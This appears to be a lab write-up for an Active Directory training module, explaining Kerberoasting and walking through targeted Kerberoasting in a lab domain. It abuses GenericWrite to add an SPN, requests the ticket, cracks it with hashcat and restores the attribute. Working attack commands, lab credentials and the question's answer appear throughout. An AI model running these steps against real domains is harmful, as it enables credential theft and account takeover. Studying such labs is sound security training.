# Service accounts

An account with a service principal name (SPN) can be asked for a service ticket by any domain user. Part of that ticket is
encrypted with a key made from the password of the account, so it can be attacked offline. This is Kerberoasting.

If you hold **GenericWrite** over an account that has no SPN, you can add one, ask for the ticket, and put things back the
way they were. Without that right over that specific account, the change is refused.

BloodHound shows who holds that right over whom. Its collector for Linux asks the domain controller directly:

```bash
bloodhound-python -c All -u svc_press -p 'Cinnamon#77' -d orchard.lab -ns 192.168.56.10 --zip
```

Tickets of type RC4 are cracked with mode **13100** of hashcat. Mode 18200 is for AS-REP responses, which is a different attack.

> Question 2: What is the password of clementine.oak?

---

# Service accounts: from GenericWrite to a password

> Module: Shares and Service Accounts
> Section: Service Accounts

## 1. Objective

> Question 2: "What is the password of clementine.oak?"

## 2. Procedure

### Step 1 — Find the right

```bash
bloodhound-python -c All -u svc_press -p 'Cinnamon#77' -d orchard.lab -ns 192.168.56.10 --zip
```

```text
INFO: Found 14 users
INFO: Done in 00M 03S
```

BloodHound shows that `svc_press` has GenericWrite over `clementine.oak`.

### Step 2 — Save the SPNs and add one

```bash
bloodyAD --host 192.168.56.10 -d orchard.lab -u svc_press -p 'Cinnamon#77' get object clementine.oak --attr servicePrincipalName
bloodyAD --host 192.168.56.10 -d orchard.lab -u svc_press -p 'Cinnamon#77' set object clementine.oak servicePrincipalName -v 'http/orchard'
```

```text
[+] clementine.oak's servicePrincipalName has been updated
```

### Step 3 — Ask for the ticket and crack it

```bash
impacket-GetUserSPNs -dc-ip 192.168.56.10 'orchard.lab/svc_press:Cinnamon#77' -request-user clementine.oak -outputfile oak.txt
hashcat -m 13100 oak.txt /usr/share/wordlists/rockyou.txt
```

```text
$krb5tgs$23$*clementine.oak$ORCHARD.LAB$...:Pumpkin2024
```

It took me 40 seconds on my laptop. First I tried without rules at 11:42 and it was enough.

### Step 4 — Clean-up

The account had no SPN before, so the attribute is left empty again:

```bash
bloodyAD --host 192.168.56.10 -d orchard.lab -u svc_press -p 'Cinnamon#77' set object clementine.oak servicePrincipalName
```

```text
[+] clementine.oak's servicePrincipalName has been updated
```

> Answer: `Pumpkin2024`

## 3. Commands

| Command | What for |
|---|---|
| `bloodyAD ... set object ... servicePrincipalName -v` | Adds the SPN |
| `impacket-GetUserSPNs ... -request-user` | Asks for the ticket of one account |
